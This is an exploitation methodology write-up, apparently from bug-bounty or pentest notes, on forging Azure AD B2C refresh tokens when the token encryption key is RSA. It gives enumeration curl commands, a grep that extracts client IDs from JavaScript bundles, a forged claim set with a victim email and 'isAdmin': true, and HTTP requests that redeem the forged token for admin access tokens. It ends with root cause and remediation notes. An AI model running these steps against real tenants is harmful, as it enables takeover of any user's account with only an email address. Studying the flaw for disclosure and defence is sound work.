# Azure B2C RSA Public Key Misuse — Arbitrary Refresh Token Forgery

## Overview

Azure Active Directory B2C custom policies use RSA key container (`TokenEncryptionKeyContainer`) to encrypt OAuth refresh tokens. Because RSA encryption operates with public key — not secret — attacker who recovers RSA public key can encrypt arbitrary refresh token payloads for any user account. Submitting forged refresh token to B2C `/token` endpoint returns valid `id_token` and `access_token`, achieving full account takeover using only victim's email address. Vulnerability requires secondary information disclosure to obtain public key, but cryptographic misuse is primary root cause.

## Indicators of Vulnerability

- Application login flow redirects through `*.b2clogin.com`, confirming Azure AD B2C with custom policies
- OpenID configuration (`/.well-known/openid-configuration?p=<policy>`) is accessible and returns `jwks_uri`
- policy name follows `b2c_1a_*` naming convention (custom policy, not built-in)
- Key discovery reveals that `TokenEncryptionKeyContainer` is configured as RSA type (not Secret/AES)
- Client-side JavaScript bundles contain hardcoded `client_id`, tenant name, and policy identifiers
- `/token` endpoint accepts `grant_type=refresh_token` without rate limiting or additional binding checks

## Exploitation Methodology

### Step 1: Enumerate Azure B2C configuration

```bash
# Identify B2C tenant and policy names from login flow or JavaScript bundles
# Pattern: <tenant>.b2clogin.com or <tenant>.onmicrosoft.com

# Fetch OpenID configuration to obtain signing keys and endpoint URLs:
curl "https://<tenant>.b2clogin.com/<tenant>.onmicrosoft.com/v2.0/.well-known/openid-configuration?p=<policy_name>"

# The response reveals:
# - token_endpoint: used later for token redemption
# - jwks_uri: signing keys (for signature verification, NOT encryption)
# - issuer: needed for forged token construction
```

```bash
# Retrieve JWK signing keys (these are public by design — for signature verification):
curl "https://<tenant>.b2clogin.com/<tenant-id>/discovery/v2.0/keys?p=<policy_name>"
```

```bash
# Extract client_id and tenant from the application's JavaScript bundles:
# Look for patterns like: client_id: "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx"
curl -s https://target.example.com/static/main.*.js | grep -oP '"client_id"\s*:\s*"[^"]+"'
```

### Step 2: Recover RSA public key

Encryption key is separate from signing keys returned by JWKS endpoint. Recovery methods vary and typically involve additional information disclosure vulnerability specific to target environment. Key may be leaked via:

- Misconfigured B2C policy that exposes key metadata
- Application source code or configuration files
- Error messages that include key material

Once recovered, confirm key type is RSA (vulnerable). If key type is `Secret` (symmetric AES), this specific attack does not apply.

### Step 3: Craft forged refresh token payload

Construct JWT claims for target account:

```json
{
  "exp": 1663250147,
  "nbf": 1663246547,
  "ver": "1.0",
  "iss": "https://<tenant>.b2clogin.com/<tenant-id>/v2.0/",  // Must match discovered issuer
  "sub": "00000000-0000-0000-0000-000000000000",              // Any UUID; can be zero
  "aud": "<client_id>",                                        // Application client ID from JS
  "acr": "<policy_name>",                                      // Policy name (e.g., b2c_1a_signup_signin)
  "iat": 1663246547,
  "auth_time": 1663242943,
  "email": "victim@example.com",                               // Target user's email
  "oid": "00000000-0000-0000-0000-000000000000",              // Object ID — can be zero for initial test
  "tid": "<tenant-id>",
  "isAdmin": true                                              // Custom claims honored verbatim if present
}
```

### Step 4: Encrypt forged payload with recovered RSA public key

```
Token forgery flow:
1. Serialize the JWT claims as JSON
2. Encrypt using RSA with the recovered public key
   (RSA-OAEP or PKCS#1v1.5 depending on the B2C configuration)
3. The resulting ciphertext is the forged refresh token value
4. No private key knowledge is required — encryption uses only the public key
```

### Step 5: Redeem forged refresh token

```http
POST /<tenant-id>/oauth2/v2.0/token?p=<policy_name> HTTP/1.1
Host: <tenant>.b2clogin.com
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token
&refresh_token=<forged_encrypted_token>
&client_id=<app_client_id>
```

Successful response returns valid `id_token` and `access_token` for victim account:

```json
{
  "access_token": "eyJ0eXAiOiJKV1Qi...",
  "id_token": "eyJ0eXAiOiJKV1Qi...",
  "token_type": "Bearer",
  "expires_in": 3600,
  "refresh_token": "<new_refresh_token>"
}
```

## Example Requests and Responses

**OpenID configuration discovery:**

```http
GET /<tenant>.onmicrosoft.com/v2.0/.well-known/openid-configuration?p=b2c_1a_signup_signin HTTP/1.1
Host: <tenant>.b2clogin.com

# Response fields of interest:
# "issuer": "https://<tenant>.b2clogin.com/<tenant-id>/v2.0/"
# "token_endpoint": "https://<tenant>.b2clogin.com/<tenant-id>/oauth2/v2.0/token"
# "jwks_uri": "https://<tenant>.b2clogin.com/<tenant-id>/discovery/v2.0/keys?p=b2c_1a_signup_signin"
```

**Token redemption with forged refresh token:**

```http
POST /<tenant-id>/oauth2/v2.0/token?p=b2c_1a_signup_signin HTTP/1.1
Host: <tenant>.b2clogin.com
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token
&refresh_token=<RSA_encrypted_forged_payload>    // Encrypted with recovered public key
&client_id=<app_client_id>

# HTTP 200: valid id_token returned for victim email
# Decode id_token to verify email claim matches victim@example.com
```

## Validation and Impact Demonstration

**CONFIRM:** Using your own account's email in forged token, produce refresh token and redeem it. Decode returned `id_token` and verify email and other claims match what you embedded. This confirms encryption key was correctly recovered and endpoint accepts forged tokens.

**EXPLOIT:** Replace email with victim's address (known from registration, user directory, or public information). Redeem forged token and use resulting `access_token` to call application's API endpoints.

**POC progression:**
1. Recover RSA public key for B2C tenant
2. Craft payload with `"email": "admin@target.example.com"`, `"isAdmin": true`
3. RSA-encrypt payload → forged refresh token
4. POST to `/oauth2/v2.0/token?p=<policy>` with `grant_type=refresh_token`
5. Receive valid `id_token` for admin account
6. Call `/api/v1/admin/users` with `access_token` — observe full access

## Key Takeaways

- RSA is asymmetric algorithm: public key encrypts, private key decrypts. Using RSA to "protect" token that server itself must decrypt means server needs private key — but anyone with public key can encrypt arbitrary content. Symmetric encryption (AES) or authenticated encryption schemes are correct for token protection.
- fix requires two changes: (1) preventing information disclosure of public key, and (2) switching `TokenEncryptionKeyContainer` from RSA to Secret (AES) type. Symmetric key must be manually generated and uploaded because of bug in Azure's built-in Secret key generation that produces incorrect key size.
- Microsoft's patch also added server-signed element to refresh token, so that even if encryption key is recovered, server can reject tokens not bearing its own signature over claims.
- This attack requires only victim's email address to forge token — no password, MFA, or session is needed. Blast radius is any user in tenant.
- Severity: **P1** (account takeover for any tenant user) when public key is recoverable. Secondary information disclosure step is gating factor.
